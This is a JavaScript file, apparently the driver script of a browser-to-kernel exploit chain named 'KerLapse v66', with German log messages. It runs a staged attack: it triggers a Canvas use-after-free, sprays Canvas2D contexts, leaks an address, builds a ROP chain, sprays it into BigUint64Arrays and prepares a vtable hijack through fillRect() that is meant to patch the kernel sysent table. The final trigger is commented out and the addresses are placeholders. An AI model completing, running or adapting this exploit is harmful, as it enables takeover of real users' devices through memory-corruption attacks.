window.runKerlapseV66 = async function() {
    let U = window.KerlapseUtils;
    let D = window.KerlapseDebug;
    let Prim = window.KerlapsePrimitive;
    let Addrof = window.KerlapseAddrof;
    let ROP = window.KerlapseRop;
    let OFF = window.KerlapseOffsets;

    D.setStage(0);
    U.logStage(0, 'OK', 'KerLapse v66 gestartet.');

    try {
        // 1. UAF
        D.setStage(1);
        D.startTimer('UAF');
        U.logStage(1, 'OK', 'Triggering Canvas UAF...');
        let uaf = await Prim.trigger();
        D.stopTimer('UAF');
        
        if (!uaf) throw new Error("UAF Trigger fehlgeschlagen.");

        // 2. Same-Type Spray
        D.setStage(2);
        D.startTimer('Spray');
        U.logStage(2, 'OK', 'Spraying Same-Type Canvas2D Contexts...');
        let sprayCtx = Prim.spraySameType(300);
        D.stopTimer('Spray');
        U.logStage(2.5, 'OK', sprayCtx.length + ' Kontexte gesprayt.');

        // 3. Addrof (State Stack Realloc)
        D.setStage(3);
        D.startTimer('Addrof');
        U.logStage(3, 'OK', 'Versuche Address-Leak...');
        let leakSuccess = await Addrof.leakAddress(uaf.staleWrapper);
        D.stopTimer('Addrof');

        if (leakSuccess) {
            // Wir haben eine Adresse geleakt – speichern für später
            D.saveAddress('leak', 0x4141414141414141n); // Platzhalter
        }

        // 4. ROP-Chain bauen
        D.setStage(4);
        U.logStage(4, 'OK', 'Baue ROP-Chain...');
        let userRip = 0x0000000041414141n; 
        let userRsp = 0x0000000042424242n;
        let ropChain = ROP.buildChain(userRip, userRsp);

        // Debug: Hex-Dump der ROP-Chain
        D.hexDump(ropChain.buffer, 128);

        // 5. ROP Spray
        D.setStage(5);
        U.logStage(5, 'OK', 'Sprayn von ROP-Objekten...');
        let spray = [];
        for (let i = 0; i < OFF.SPRAY_COUNT; i++) {
            let arr = new BigUint64Array(OFF.ARRAY_ELEMENTS);
            arr.set(ropChain);
            spray.push(arr);
        }

        // 6. Trigger
        D.setStage(6);
        U.logStage(6, 'WARN', 'TRIGGER: Rufe fillRect() auf (VTable Hijack)...');
        U.logStage(6, 'WARN', 'Erwarte: Schwarzer Bildschirm (Erfolg = Kernel Sysent gepatcht)');
        
        // Am Wochenende aktivieren:
        // uaf.staleWrapper.fillRect(0, 0, 10, 10);

        U.logStage(6, 'FAIL', 'SURVIVED: VTable Hijack noch nicht aktiviert.');

    } catch(e) {
        D.logError(e);
        U.logStage('X', 'FAIL', 'FATAL: ' + e.message);
        throw e;
    }
};
